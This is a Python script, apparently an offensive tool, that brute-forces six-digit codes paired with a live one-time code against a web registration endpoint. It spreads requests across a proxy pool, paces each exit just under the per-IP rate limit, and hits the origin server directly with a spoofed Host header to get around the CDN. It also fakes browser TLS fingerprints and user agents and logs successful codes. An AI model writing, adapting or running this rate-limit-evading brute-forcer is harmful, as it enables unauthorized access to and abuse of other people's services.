#!/usr/bin/env python3
"""Paced dual-channel sweeper template.

One worker per (egress exit, channel). Each worker paces itself at ~90-100% of that channel's
measured per-IP bucket, backing off on 429 and creeping back on success. All workers pull
credentials from one shared queue so both channels work through the same space.

Channels:
  cf     -> https://<cdn-host><CF_PATH>            (edge quota, e.g. ~20/min/IP)
  origin -> https://<origin-ip><ORIGIN_PATH> + Host: <vhost>   (origin quota, e.g. ~10/min/IP)

Env:
  POOLF    json list of proxies (http://ip:port)        default live.json
  OTP      the live one-time code the second field is tested against
  PER_CF   requests/min per exit on the CDN channel     default 18
  PER_OR   requests/min per exit on the origin channel  default 8
  HOTLIST  file with candidate values to try first (one per line)
  RAND     set to 1 to sample the whole space after HOTLIST drains
  TEMPLATE json body template with {cand} and {otp} placeholders

Stop conditions: a valid application success payload (HIT), or N consecutive auth failures
(the OTP expired -> every further request is wasted).
"""
import json
import os
import random
import threading
import time

import curl_cffi.requests as requests

CF_HOST = os.environ.get("CF_HOST", "")
OR_IP = os.environ.get("OR_IP", "")
CF_PATH = os.environ.get("CF_PATH", "/api/user/register")
ORIGIN_PATH = os.environ.get("ORIGIN_PATH", "/api/app/user/register")
VHOST = os.environ.get("VHOST", "")
OTP = os.environ.get("OTP", "").strip()
PER_CF = float(os.environ.get("PER_CF", "18"))
PER_OR = float(os.environ.get("PER_OR", "8"))
HOTLIST = os.environ.get("HOTLIST", "")
RAND = bool(os.environ.get("RAND"))
POOLF = os.environ.get("POOLF", "live.json")
TEMPLATE = json.loads(os.environ.get("TEMPLATE", '{"code":"{cand}","otp":"{otp}"}'))
EXP_LIMIT = int(os.environ.get("EXP_LIMIT", "5"))
MAX_SECONDS = int(os.environ.get("MAX_SECONDS", "420"))
UA = ("Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 "
      "(KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1")

lock = threading.Lock()
stop = threading.Event()
stats = {"n": 0, "bad": 0, "exp": 0, "lim": 0, "err": 0, "oth": 0, "hit": None}
queue = []


def next_cand():
    with lock:
        if queue:
            return queue.pop(0)
        if RAND:
            return f"{random.randint(0, 999999):06d}"
        return None


def classify(r, ok_key="code", ok_val=200):
    """Map a response to lim / exp / bad / HIT / oth. Never trust status alone."""
    if r.status_code == 429:
        return "lim"
    try:
        j = r.json()
    except Exception:
        return "oth"  # HTML/phpinfo/captive portal from a fake exit
    s = json.dumps(j, ensure_ascii=False)
    if r.status_code == 200 and (j.get(ok_key) == ok_val or j.get("status") == "success"):
        return "HIT"
    if any(k in s for k in ("已过期", "expired")):
        return "exp"
    if r.status_code in (400, 422):
        return "bad"
    return "oth"


def worker(proxy, chan):
    sess = requests.Session()
    if chan == "cf":
        url, hdr, base = f"https://{CF_HOST}{CF_PATH}", {"User-Agent": UA}, 60.0 / PER_CF
    else:
        url, hdr = f"https://{OR_IP}{ORIGIN_PATH}", {"Host": VHOST, "User-Agent": UA}
        base = 60.0 / PER_OR
    gap, fails = base, 0
    while not stop.is_set():
        cand = next_cand()
        if cand is None:
            return
        body = {k: (v.format(cand=cand, otp=OTP) if isinstance(v, str) else v)
                for k, v in TEMPLATE.items()}
        t0 = time.time()
        try:
            r = sess.post(url, json=body, headers=hdr,
                          proxies={"http": proxy, "https": proxy},
                          impersonate="chrome120", timeout=20, verify=False)
            k = classify(r)
        except Exception:
            k = "err"
        with lock:
            stats[k] = stats.get(k, 0) + 1
            stats["n"] += 1
            if k == "HIT":
                stats["hit"] = cand
                open("HIT.txt", "a").write(f"{cand}\t{proxy}\t{chan}\n")
                print(f"*** HIT {cand} via {chan} {proxy} ***", flush=True)
                stop.set()
            if k == "exp" and stats["exp"] >= EXP_LIMIT:
                stop.set()
        if k in ("err", "oth"):
            fails += 1
            if fails >= 5:
                return
        else:
            fails = 0
        gap = min(gap * 1.6, base * 4) if k == "lim" else max(base, gap * 0.97)
        el = time.time() - t0
        if el < gap:
            time.sleep(gap - el)


def main():
    global queue
    if not OTP:
        print("no OTP supplied")
        return
    if HOTLIST and os.path.exists(HOTLIST):
        queue = [l.strip() for l in open(HOTLIST) if l.strip()]
        random.shuffle(queue)
        print(f"[hot] {len(queue)} candidates queued first", flush=True)
    pool = json.load(open(POOLF))
    if isinstance(pool, dict):
        pool = list(pool.keys())
    pool = [p if str(p).startswith(("http", "socks")) else f"http://{p}" for p in pool]
    print(f"[pool] {len(pool)} exits  CF {PER_CF}/min + ORIGIN {PER_OR}/min", flush=True)
    for p in pool:
        for ch in ("cf", "origin"):
            threading.Thread(target=worker, args=(p, ch), daemon=True).start()
    t0 = time.time()
    while not stop.is_set() and time.time() - t0 < MAX_SECONDS:
        time.sleep(10)
        with lock:
            s = dict(stats)
        print(f"[{int(time.time()-t0)}s] n={s['n']} bad={s['bad']} exp={s['exp']} "
              f"lim={s['lim']} err={s['err']} oth={s['oth']} hit={s['hit']}", flush=True)
        if s["exp"] >= EXP_LIMIT:
            break
    stop.set()
    print(json.dumps(stats), flush=True)


if __name__ == "__main__":
    main()
